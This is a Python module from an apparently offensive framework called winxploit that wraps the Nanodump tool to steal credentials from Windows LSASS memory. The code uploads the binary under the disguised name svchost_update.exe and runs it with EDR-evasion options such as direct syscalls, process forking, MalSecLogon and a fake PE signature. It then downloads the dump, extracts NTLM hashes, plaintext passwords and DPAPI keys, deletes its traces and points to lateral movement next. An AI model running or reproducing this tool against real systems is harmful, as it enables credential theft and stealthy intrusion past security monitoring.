"""
winxploit.modules.credential.lsass.nanodump - Nanodump Stealthy LSASS Dump
============================================================================

Wrapper for the Nanodump tool, which creates LSASS process memory dumps
using direct system calls (syscalls) to bypass userland API hooking by
EDR/AV products.

**Mechanism**: Nanodump is designed for stealth.  Unlike traditional
approaches that call ``MiniDumpWriteDump`` via the Win32 API (which is
heavily hooked by EDR agents), Nanodump:

1. **Direct syscalls** -- Uses ``NtReadVirtualMemory`` via raw
   ``syscall`` instructions, bypassing ntdll.dll hooks placed by EDR.
2. **Fork process** (optional) -- Creates a snapshot (fork) of the
   LSASS process using ``NtCreateProcessEx``, then dumps the fork
   instead of the live LSASS process.  This avoids triggering
   ``PROCESS_VM_READ`` access on the real lsass.exe PID.
3. **Custom dump format** -- Optionally writes a proprietary dump
   format that does not match the standard minidump signature,
   evading static content inspection.  The dump can be restored
   to a valid minidump offline.
4. **Memory-only operation** (advanced) -- Can operate entirely in
   memory without writing the dump to disk on the target.

After the dump is created and downloaded, it is parsed locally using
pypykatz to extract credentials.

OPSEC Considerations:
    - Direct syscalls avoid ntdll.dll hooks (bypasses most userland EDR)
    - Fork technique avoids direct LSASS process handle with VM_READ
    - Binary upload required (but smaller and less signatured than mimikatz)
    - Dump file written to disk (temporary, cleaned up after download)
    - Process creation logged (Event ID 4688)
    - Kernel-level ETW telemetry may still detect the activity
    - Custom dump format avoids YARA-based content detection

MITRE ATT&CK:
    T1003.001 - OS Credential Dumping: LSASS Memory
    T1106     - Native API

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import os
import tempfile
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.defense_check import (
    check_credential_guard,
    check_edr_presence,
)
from winxploit.utils.locale import (
    parse_whoami_priv,
    sanitize_command_arg,
)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFAULT_DUMP_PATH = "C:\\Windows\\Temp\\debug.dmp"
_DEFAULT_UPLOAD_DIR = "C:\\Windows\\Temp"

# Valid output formats for nanodump
_DUMP_FORMATS = ["minidump", "custom"]

# Nanodump CLI flag descriptions
_NANODUMP_FLAGS: dict[str, str] = {
    "--write": "Write dump to disk at specified path",
    "--fork": "Fork LSASS before dumping (avoids direct handle)",
    "--dup": "Duplicate existing LSASS handle instead of opening new one",
    "--malseclogon": "Leak LSASS handle via MalSecLogon technique",
    "--elevate-handle": "Elevate duplicated handle to full access",
    "--syscalls": "Use direct syscalls instead of Win32 API",
    "--valid-sig": "Write a valid PE signature to evade content inspection",
    "--binary": "Path to the nanodump binary on the target",
}


class NanodumpModule(BaseModule):
    """Stealthy LSASS dump using Nanodump with direct syscalls.

    Nanodump creates LSASS process memory dumps while evading common
    EDR detection mechanisms.  It uses direct system calls to bypass
    userland API hooks and optionally forks the LSASS process to
    avoid suspicious process handle operations.

    The dump is created on the target, downloaded locally, and parsed
    using pypykatz to extract credentials.

    Typical workflow::

        winxploit> use credential/lsass/nanodump
        winxploit> set SESSION 1
        winxploit> set NANODUMP_PATH /opt/nanodump/nanodump.exe
        winxploit> set USE_SYSCALLS true
        winxploit> set FORK true
        winxploit> run
    """

    # -- Module metadata ----------------------------------------------------

    name = "credential/lsass/nanodump"
    description = (
        "Stealthy LSASS dump via Nanodump with direct syscalls "
        "and optional process forking"
    )
    authors = [
        "helpsystems",
        "Hackchive Labs",
    ]
    references = [
        "https://github.com/helpsystems/nanodump",
        "https://attack.mitre.org/techniques/T1003/001/",
        "https://attack.mitre.org/techniques/T1106/",
        "https://www.thehacker.recipes/ad/movement/credentials/dumping/lsass",
    ]
    mitre_attack = ["T1003.001", "T1106"]
    target_os = [
        "Windows 10",
        "Windows 11",
        "Windows Server 2016",
        "Windows Server 2019",
        "Windows Server 2022",
    ]
    required_privileges = ["SeDebugPrivilege", "Administrator"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "Binary upload to disk (nanodump executable)",
        "Process creation (nanodump executable)",
        "Direct syscall invocation (bypasses API hooks)",
        "Optional: LSASS process fork via NtCreateProcessEx",
        "Dump file written to disk (temporary)",
        "Event ID 4688 (Process Creation)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # Internal state for cleanup
    _uploaded_binary_path: str = ""
    _remote_dump_path: str = ""
    _local_dump_path: str = ""
    _artifacts: list[Artifact] = []

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session ID to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="NANODUMP_PATH",
            description="Local path to the nanodump executable",
            option_type=OptionType.PATH,
            required=True,
        )
        self.register_option(
            name="USE_SYSCALLS",
            description="Use direct syscalls to bypass API hooks (recommended)",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="FORK",
            description="Fork LSASS process before dumping (avoids direct handle)",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )
        self.register_option(
            name="DUP_HANDLE",
            description="Duplicate existing LSASS handle instead of opening new one",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )
        self.register_option(
            name="MALSECLOGON",
            description="Use MalSecLogon technique to obtain LSASS handle",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )
        self.register_option(
            name="DUMP_PATH",
            description="Remote path to write the LSASS dump",
            option_type=OptionType.STRING,
            required=False,
            default=_DEFAULT_DUMP_PATH,
        )
        self.register_option(
            name="UPLOAD_DIR",
            description="Remote directory to upload nanodump binary",
            option_type=OptionType.STRING,
            required=False,
            default=_DEFAULT_UPLOAD_DIR,
        )
        self.register_option(
            name="REMOTE_FILENAME",
            description="Remote filename for the uploaded binary (obfuscation)",
            option_type=OptionType.STRING,
            required=False,
            default="svchost_update.exe",
        )
        self.register_option(
            name="VALID_SIGNATURE",
            description="Write a valid PE signature to the dump (content evasion)",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )
        self.register_option(
            name="CLEANUP",
            description="Delete uploaded binary and dump after extraction",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="PARSE_DUMP",
            description="Parse the dump file locally with pypykatz",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="ELEVATE_HANDLE",
            description="Elevate duplicated handle to full access rights",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify prerequisites for nanodump execution.

        Checks:
        1. Nanodump binary exists locally
        2. Session has SeDebugPrivilege or Administrator context
        3. Target architecture compatibility
        4. Security product detection for OPSEC assessment
        """
        requirements: list[str] = []
        nano_path = self.get_option("NANODUMP_PATH")

        if not nano_path:
            requirements.append("NANODUMP_PATH must be set")

        if requirements:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details="Missing configuration",
                requirements=requirements,
            )

        try:
            # Check local binary
            safe_path = sanitize_command_arg(nano_path)
            check_cmd = f"test -f '{safe_path}' && echo EXISTS || echo MISSING"
            result = await session.execute(check_cmd)
            stdout = result.stdout if hasattr(result, "stdout") else str(result)

            if "MISSING" in (stdout or ""):
                return CheckResult(
                    vulnerable=False,
                    confidence=0.0,
                    details=f"Nanodump binary not found at {nano_path}",
                    requirements=[f"Place nanodump binary at {nano_path}"],
                )

            # Check for Credential Guard / PPL before attempting dump
            cred_guard, lsa_ppl = await check_credential_guard(session)
            if cred_guard:
                return CheckResult(
                    vulnerable=False,
                    confidence=0.9,
                    details=(
                        "Credential Guard is active -- LSASS memory is "
                        "protected by VBS. Nanodump cannot dump credentials."
                    ),
                    requirements=["Disable Credential Guard"],
                )
            if lsa_ppl:
                fork = self.get_option("FORK")
                if not fork:
                    return CheckResult(
                        vulnerable=True,
                        confidence=0.3,
                        details=(
                            "LSASS is running as PPL (RunAsPPL=1). "
                            "Consider enabling FORK option or using a "
                            "PPL bypass first."
                        ),
                    )

            # Check privileges using locale-aware parser
            priv_result = await self._exec(session, "whoami /priv")
            privileges = parse_whoami_priv(priv_result[0])
            has_debug = any(
                p.name == "SeDebugPrivilege" and p.enabled for p in privileges
            )

            admin_check = await self._exec(
                session,
                "net session >nul 2>&1 && echo ADMIN || echo NOADMIN",
            )
            is_admin = "ADMIN" in admin_check[0] and "NOADMIN" not in admin_check[0]

            if not has_debug and not is_admin:
                return CheckResult.not_vulnerable(
                    details=(
                        "Current context lacks SeDebugPrivilege and is "
                        "not running as Administrator"
                    ),
                )

            # Check target architecture
            arch = await self._get_target_architecture(session)

            # Detect security products for OPSEC assessment
            edr_info = await self._detect_edr(session)

            details_parts: list[str] = [
                f"Nanodump binary available ({nano_path})",
                f"{'SeDebugPrivilege' if has_debug else 'Administrator'} context confirmed",
            ]

            if arch:
                details_parts.append(f"Target architecture: {arch}")

            confidence = 0.90

            if edr_info["edr_detected"]:
                use_syscalls = self.get_option("USE_SYSCALLS")
                fork = self.get_option("FORK")

                if use_syscalls and fork:
                    details_parts.append(
                        f"EDR detected ({edr_info['edr_name']}) but "
                        f"syscalls + fork mode should bypass userland hooks"
                    )
                    confidence = 0.70
                elif use_syscalls:
                    details_parts.append(
                        f"EDR detected ({edr_info['edr_name']}). "
                        f"Syscalls enabled but consider --fork for better evasion"
                    )
                    confidence = 0.60
                else:
                    details_parts.append(
                        f"EDR detected ({edr_info['edr_name']}) and "
                        f"syscalls disabled. Detection is likely."
                    )
                    confidence = 0.30

            if edr_info.get("kernel_etw"):
                details_parts.append(
                    "WARNING: Kernel ETW providers detected. "
                    "Syscall-level evasion may be insufficient."
                )
                confidence = min(confidence, 0.50)

            return CheckResult.likely_vulnerable(
                confidence=confidence,
                details=". ".join(details_parts),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Prerequisites check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Upload nanodump, execute dump, download, parse, and cleanup.

        Execution flow:
        1. Upload nanodump binary to target
        2. Build and execute the nanodump command with configured options
        3. Verify dump file creation
        4. Download dump to local system
        5. Restore dump format if custom format was used
        6. Parse dump with pypykatz
        7. Clean up remote artifacts
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        self._artifacts = []
        all_credentials: list[CredentialInfo] = []
        structured: dict[str, Any] = {
            "dump_path": "",
            "dump_size": 0,
            "technique": {
                "syscalls": False,
                "fork": False,
                "dup_handle": False,
                "malseclogon": False,
            },
            "credentials": [],
        }

        nano_path = self.get_option("NANODUMP_PATH")
        use_syscalls = self.get_option("USE_SYSCALLS")
        fork = self.get_option("FORK")
        dup_handle = self.get_option("DUP_HANDLE")
        malseclogon = self.get_option("MALSECLOGON")
        dump_path = self.get_option("DUMP_PATH")
        upload_dir = self.get_option("UPLOAD_DIR")
        remote_filename = self.get_option("REMOTE_FILENAME")
        valid_sig = self.get_option("VALID_SIGNATURE")
        do_cleanup = self.get_option("CLEANUP")
        parse_dump = self.get_option("PARSE_DUMP")
        elevate_handle = self.get_option("ELEVATE_HANDLE")

        # Sanitize user-controlled path components
        upload_dir = sanitize_command_arg(upload_dir)
        remote_filename = sanitize_command_arg(remote_filename)
        dump_path = sanitize_command_arg(dump_path)

        remote_binary_path = f"{upload_dir}\\{remote_filename}"
        self._uploaded_binary_path = remote_binary_path
        self._remote_dump_path = dump_path

        structured["technique"]["syscalls"] = use_syscalls
        structured["technique"]["fork"] = fork
        structured["technique"]["dup_handle"] = dup_handle
        structured["technique"]["malseclogon"] = malseclogon

        output_lines.append("=" * 70)
        output_lines.append("  Nanodump -- Stealthy LSASS Memory Dump")
        output_lines.append("=" * 70)
        output_lines.append("")
        output_lines.append(f"  Binary:     {nano_path}")
        output_lines.append(f"  Remote:     {remote_binary_path}")
        output_lines.append(f"  Dump path:  {dump_path}")
        output_lines.append(f"  Syscalls:   {'Yes' if use_syscalls else 'No'}")
        output_lines.append(f"  Fork:       {'Yes' if fork else 'No'}")
        output_lines.append(f"  Dup handle: {'Yes' if dup_handle else 'No'}")
        output_lines.append(f"  MalSecLogon:{'Yes' if malseclogon else 'No'}")
        output_lines.append(f"  Valid sig:  {'Yes' if valid_sig else 'No'}")
        output_lines.append(f"  Cleanup:    {'Yes' if do_cleanup else 'No'}")
        output_lines.append("")

        try:
            # ---------------------------------------------------------------
            # Step 1: Upload nanodump binary
            # ---------------------------------------------------------------
            output_lines.append("[*] Uploading nanodump binary ...")

            upload_ok = await session.upload(nano_path, remote_binary_path)
            if not upload_ok:
                return ModuleResult.failure(
                    error=(
                        f"Failed to upload nanodump to {remote_binary_path}. "
                        f"Binary may have been quarantined by security software."
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] Binary uploaded to {remote_binary_path}")
            self._artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=remote_binary_path,
                    action=ArtifactAction.UPLOADED,
                    cleanup_command=f'del /f /q "{remote_binary_path}"',
                    description="Nanodump binary uploaded for LSASS dumping",
                )
            )
            output_lines.append("")

            # ---------------------------------------------------------------
            # Step 2: Build and execute nanodump command
            # ---------------------------------------------------------------
            output_lines.append("[*] Executing nanodump ...")

            cmd = self._build_nanodump_command(
                binary_path=remote_binary_path,
                dump_path=dump_path,
                use_syscalls=use_syscalls,
                fork=fork,
                dup_handle=dup_handle,
                malseclogon=malseclogon,
                valid_sig=valid_sig,
                elevate_handle=elevate_handle,
            )

            output_lines.append(f"[*] Command: {cmd}")
            result = await self._exec(session, cmd)
            stdout, stderr, rc = result
            combined_output = stdout + stderr

            # Parse nanodump output for success/failure indicators
            if "success" in combined_output.lower() or "done" in combined_output.lower():
                output_lines.append("[+] Nanodump reports success")
            elif rc != 0:
                error_msg = self._parse_nanodump_error(combined_output, rc)
                return ModuleResult.failure(
                    error=f"Nanodump execution failed: {error_msg}",
                    output="\n".join(output_lines),
                )

            output_lines.append("")

            # ---------------------------------------------------------------
            # Step 3: Verify dump file
            # ---------------------------------------------------------------
            output_lines.append("[*] Verifying dump file ...")

            verify_result = await self._exec(
                session,
                f'if exist "{dump_path}" (echo DUMP_EXISTS) '
                f"else (echo DUMP_MISSING)",
            )

            if "DUMP_MISSING" in verify_result[0]:
                return ModuleResult.failure(
                    error=(
                        f"Dump file not created at {dump_path}. "
                        f"Nanodump may have been blocked by security "
                        f"software or encountered an error."
                    ),
                    output="\n".join(output_lines),
                )

            # Get dump size
            size_result = await self._exec(
                session,
                f'for %I in ("{dump_path}") do @echo %~zI',
            )
            try:
                dump_size = int(size_result[0].strip())
            except (ValueError, IndexError):
                dump_size = 0

            structured["dump_path"] = dump_path
            structured["dump_size"] = dump_size

            output_lines.append(
                f"[+] Dump file verified: {dump_path} "
                f"({self._format_size(dump_size)})"
            )

            self._artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=dump_path,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f /q "{dump_path}"',
                    description="LSASS memory dump created by nanodump",
                )
            )
            output_lines.append("")

            # ---------------------------------------------------------------
            # Step 4: Download dump file
            # ---------------------------------------------------------------
            output_lines.append("[*] Downloading dump file ...")

            local_dump = tempfile.mktemp(suffix=".dmp", prefix="nanodump_")
            self._local_dump_path = local_dump

            download_ok = await session.download(dump_path, local_dump)
            if not download_ok:
                output_lines.append(
                    "[-] Failed to download dump. It remains on target "
                    f"at {dump_path} for manual retrieval."
                )
                if parse_dump:
                    return ModuleResult.failure(
                        error="Failed to download dump file from target",
                        output="\n".join(output_lines),
                    )
            else:
                output_lines.append(f"[+] Dump downloaded to {local_dump}")
            output_lines.append("")

            # ---------------------------------------------------------------
            # Step 5: Restore dump format (if custom/invalid signature)
            # ---------------------------------------------------------------
            if valid_sig and download_ok:
                output_lines.append(
                    "[*] Restoring dump signature for parsing ..."
                )
                restored = self._restore_dump_signature(local_dump)
                if restored:
                    output_lines.append("[+] Dump signature restored")
                else:
                    output_lines.append(
                        "[*] Dump appears to already have valid signature"
                    )
                output_lines.append("")

            # ---------------------------------------------------------------
            # Step 6: Parse dump with pypykatz
            # ---------------------------------------------------------------
            if parse_dump and download_ok:
                output_lines.append("[*] Parsing dump with pypykatz ...")

                try:
                    parsed_creds = await self._parse_dump_with_pypykatz(
                        local_dump
                    )
                    structured["credentials"] = parsed_creds

                    for cred in parsed_creds:
                        ci = self._to_credential_info(cred)
                        if ci:
                            all_credentials.append(ci)

                    output_lines.append(
                        f"[+] Extracted {len(all_credentials)} credential(s)"
                    )
                    self._format_credential_summary(
                        output_lines, all_credentials
                    )

                except ImportError:
                    output_lines.append(
                        "[-] pypykatz is not installed. "
                        "Install with: pip install pypykatz"
                    )
                    output_lines.append(
                        f"[*] Raw dump saved to {local_dump}"
                    )
                except Exception as parse_exc:
                    output_lines.append(
                        f"[-] Failed to parse dump: {parse_exc}"
                    )
                    output_lines.append(
                        f"[*] Raw dump saved to {local_dump}"
                    )
                output_lines.append("")

            # ---------------------------------------------------------------
            # Step 7: Cleanup
            # ---------------------------------------------------------------
            if do_cleanup:
                output_lines.append("[*] Cleaning up remote artifacts ...")

                # Delete dump file
                dump_deleted = await self._delete_remote_file(
                    session, dump_path
                )
                if dump_deleted:
                    output_lines.append(f"[+] Deleted dump: {dump_path}")
                else:
                    output_lines.append(f"[-] Failed to delete: {dump_path}")

                # Delete binary
                binary_deleted = await self._delete_remote_file(
                    session, remote_binary_path
                )
                if binary_deleted:
                    output_lines.append(
                        f"[+] Deleted binary: {remote_binary_path}"
                    )
                else:
                    output_lines.append(
                        f"[-] Failed to delete: {remote_binary_path}"
                    )

                output_lines.append("")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Nanodump module failed: {exc}",
                output="\n".join(output_lines),
            )

        # -------------------------------------------------------------------
        # Summary
        # -------------------------------------------------------------------
        technique_desc = []
        if use_syscalls:
            technique_desc.append("direct syscalls")
        if fork:
            technique_desc.append("process fork")
        if dup_handle:
            technique_desc.append("handle duplication")
        if malseclogon:
            technique_desc.append("MalSecLogon")

        output_lines.append("=" * 70)
        output_lines.append(
            f"  COMPLETE -- {len(all_credentials)} credential(s) extracted"
        )
        output_lines.append(
            f"  Technique: {', '.join(technique_desc) or 'standard'}"
        )
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)

        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data=structured,
            credentials_found=all_credentials,
            artifacts_created=self._artifacts,
            mitre_techniques_used=["T1003.001", "T1106"],
            next_recommended=[
                "credential/lsass/pypykatz_module",
                "lateral/psexec",
                "lateral/wmiexec",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Delete uploaded binary and dump from the target system."""
        success = True

        # Remote binary
        if self._uploaded_binary_path:
            try:
                ok = await self._delete_remote_file(
                    session, self._uploaded_binary_path
                )
                if not ok:
                    success = False
            except Exception:
                success = False

        # Remote dump
        if self._remote_dump_path:
            try:
                ok = await self._delete_remote_file(
                    session, self._remote_dump_path
                )
                if not ok:
                    success = False
            except Exception:
                success = False

        # Local dump
        if self._local_dump_path:
            try:
                if os.path.exists(self._local_dump_path):
                    os.unlink(self._local_dump_path)
            except Exception:
                success = False

        return success

    # ======================================================================
    # Command building
    # ======================================================================

    @staticmethod
    def _build_nanodump_command(
        binary_path: str,
        dump_path: str,
        use_syscalls: bool = True,
        fork: bool = False,
        dup_handle: bool = False,
        malseclogon: bool = False,
        valid_sig: bool = False,
        elevate_handle: bool = False,
    ) -> str:
        """Build the nanodump command line with configured options.

        Nanodump supports multiple evasion techniques that can be
        combined for maximum stealth.
        """
        parts: list[str] = [f'"{binary_path}"']

        # Output path
        parts.append(f'--write "{dump_path}"')

        # Syscall mode
        if use_syscalls:
            parts.append("--syscalls")

        # Process fork
        if fork:
            parts.append("--fork")

        # Handle duplication
        if dup_handle:
            parts.append("--dup")

        # MalSecLogon technique
        if malseclogon:
            parts.append("--malseclogon")

        # Elevate handle
        if elevate_handle:
            parts.append("--elevate-handle")

        # Valid PE signature
        if valid_sig:
            parts.append("--valid-sig")

        return " ".join(parts)

    # ======================================================================
    # Error handling
    # ======================================================================

    @staticmethod
    def _parse_nanodump_error(output: str, rc: int) -> str:
        """Parse nanodump output for specific error conditions."""
        output_lower = output.lower()

        if "access denied" in output_lower or "access is denied" in output_lower:
            return (
                "Access denied. SeDebugPrivilege may not be enabled, "
                "or EDR blocked the LSASS process handle."
            )

        if "not found" in output_lower:
            return "LSASS process not found."

        if "could not open" in output_lower:
            return (
                "Could not open LSASS process handle. "
                "Try --fork or --dup-handle options."
            )

        if "antivirus" in output_lower or "defender" in output_lower:
            return (
                "Security software appears to have blocked execution. "
                "Consider AMSI/ETW evasion before retrying."
            )

        if "signature" in output_lower:
            return "PE signature validation failed."

        return f"Unknown error (exit code {rc}): {output.strip()[:200]}"

    # ======================================================================
    # Dump processing
    # ======================================================================

    @staticmethod
    def _restore_dump_signature(dump_path: str) -> bool:
        """Restore the MiniDump signature if nanodump used custom format.

        Nanodump with --valid-sig writes a fake PE header over the
        minidump signature.  This restores the ``MDMP`` magic bytes
        so pypykatz can parse the file.
        """
        try:
            with open(dump_path, "r+b") as f:
                header = f.read(4)
                if header == b"MDMP":
                    return False  # Already valid
                # Restore MDMP signature
                f.seek(0)
                f.write(b"MDMP")
            return True
        except Exception:
            return False

    @staticmethod
    async def _parse_dump_with_pypykatz(
        dump_path: str,
    ) -> list[dict[str, Any]]:
        """Parse a minidump file using pypykatz.

        Returns a list of credential dicts with keys: cred_type,
        domain, username, value, ssp.
        """
        try:
            from pypykatz.pypykatz import pypykatz

            result = pypykatz.parse_minidump_file(dump_path)
        except ImportError:
            raise ImportError(
                "pypykatz is required for dump parsing. "
                "Install with: pip install pypykatz"
            ) from None

        credentials: list[dict[str, Any]] = []

        for luid, session_data in (result.logon_sessions or {}).items():
            base = {
                "username": session_data.username or "",
                "domain": session_data.domainname or "",
            }

            # MSV (NTLM)
            for msv in (session_data.msv_creds or []):
                if hasattr(msv, "NThash") and msv.NThash:
                    credentials.append({
                        **base,
                        "cred_type": "ntlm_hash",
                        "value": msv.NThash.hex() if isinstance(msv.NThash, bytes) else str(msv.NThash),
                        "ssp": "msv",
                    })

            # WDigest
            for wdigest in (session_data.wdigest_creds or []):
                if hasattr(wdigest, "password") and wdigest.password:
                    credentials.append({
                        **base,
                        "cred_type": "plaintext",
                        "value": wdigest.password,
                        "ssp": "wdigest",
                    })

            # Kerberos
            for kerb in (session_data.kerberos_creds or []):
                if hasattr(kerb, "password") and kerb.password:
                    credentials.append({
                        **base,
                        "cred_type": "plaintext",
                        "value": kerb.password,
                        "ssp": "kerberos",
                    })

            # SSP
            for ssp in (session_data.ssp_creds or []):
                if hasattr(ssp, "password") and ssp.password:
                    credentials.append({
                        **base,
                        "cred_type": "plaintext",
                        "value": ssp.password,
                        "ssp": "ssp",
                    })

            # DPAPI
            for dpapi in (session_data.dpapi_creds or []):
                if hasattr(dpapi, "masterkey") and dpapi.masterkey:
                    credentials.append({
                        **base,
                        "cred_type": "dpapi_masterkey",
                        "value": dpapi.masterkey.hex() if isinstance(dpapi.masterkey, bytes) else str(dpapi.masterkey),
                        "ssp": "dpapi",
                    })

        return [c for c in credentials if c.get("value") and c["value"] != "(null)"]

    # ======================================================================
    # Security detection
    # ======================================================================

    async def _detect_edr(self, session: Any) -> dict[str, Any]:
        """Detect EDR products and kernel-level telemetry on target."""
        info: dict[str, Any] = {
            "edr_detected": False,
            "edr_name": "",
            "kernel_etw": False,
        }

        try:
            edr_products = await check_edr_presence(session)
            if edr_products:
                info["edr_detected"] = True
                info["edr_name"] = edr_products[0]
        except Exception as exc:
            import logging
            logging.getLogger(__name__).debug(
                "EDR detection failed: %s", exc
            )

        try:
            # Check for kernel-level ETW (Threat Intelligence provider)
            etw_check = await self._exec(
                session,
                "powershell.exe -NoProfile -Command \""
                "Get-EtwTraceProvider -Guid "
                "'{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}' "
                "2>$null | Select-Object -ExpandProperty SessionName\"",
            )
            if etw_check[0].strip():
                info["kernel_etw"] = True
        except Exception as exc:
            import logging
            logging.getLogger(__name__).debug(
                "ETW provider check failed: %s", exc
            )

        return info

    async def _get_target_architecture(
        self, session: Any
    ) -> str:
        """Determine the target system's processor architecture."""
        try:
            result = await self._exec(
                session,
                "echo %PROCESSOR_ARCHITECTURE%",
            )
            arch = result[0].strip()
            if arch and "%" not in arch:
                return arch
        except Exception:
            pass
        return ""

    # ======================================================================
    # Utility helpers
    # ======================================================================

    async def _exec(
        self, session: Any, command: str
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    @staticmethod
    async def _delete_remote_file(session: Any, path: str) -> bool:
        """Delete a file on the remote target and verify deletion."""
        try:
            await session.execute(f'del /f /q "{path}"')
            verify = await session.execute(
                f'if exist "{path}" (echo EXISTS) else (echo DELETED)'
            )
            verify_out = (
                verify.stdout if hasattr(verify, "stdout") else str(verify)
            )
            return "DELETED" in (verify_out or "")
        except Exception:
            return False

    @staticmethod
    def _format_size(size_bytes: int) -> str:
        """Format byte count into human-readable size string."""
        if size_bytes == 0:
            return "unknown size"
        for unit in ("B", "KB", "MB", "GB"):
            if size_bytes < 1024:
                return f"{size_bytes:.1f} {unit}"
            size_bytes /= 1024
        return f"{size_bytes:.1f} TB"

    @staticmethod
    def _to_credential_info(cred: dict[str, Any]) -> CredentialInfo | None:
        """Convert a parsed credential dict to CredentialInfo."""
        if not cred.get("value"):
            return None
        return CredentialInfo(
            cred_type=cred.get("cred_type", "unknown"),
            domain=cred.get("domain", ""),
            username=cred.get("username", ""),
            value=cred["value"],
            source=f"nanodump ({cred.get('ssp', 'unknown')} SSP)",
        )

    @staticmethod
    def _format_credential_summary(
        output_lines: list[str],
        credentials: list[CredentialInfo],
    ) -> None:
        """Append formatted credential summary to output_lines."""
        if not credentials:
            output_lines.append("  (no credentials extracted)")
            return

        output_lines.append("")
        output_lines.append(
            f"  {'Type':<16} {'Domain':<16} {'Username':<20} {'Value'}"
        )
        output_lines.append(
            f"  {'----':<16} {'------':<16} {'--------':<20} {'-----'}"
        )

        for cred in credentials:
            value = cred.value
            if cred.cred_type == "plaintext" and len(value) > 4:
                value = value[:4] + "*" * min(len(value) - 4, 8)
            elif len(value) > 36:
                value = value[:33] + "..."

            output_lines.append(
                f"  {cred.cred_type:<16} {cred.domain:<16} "
                f"{cred.username:<20} {value}"
            )
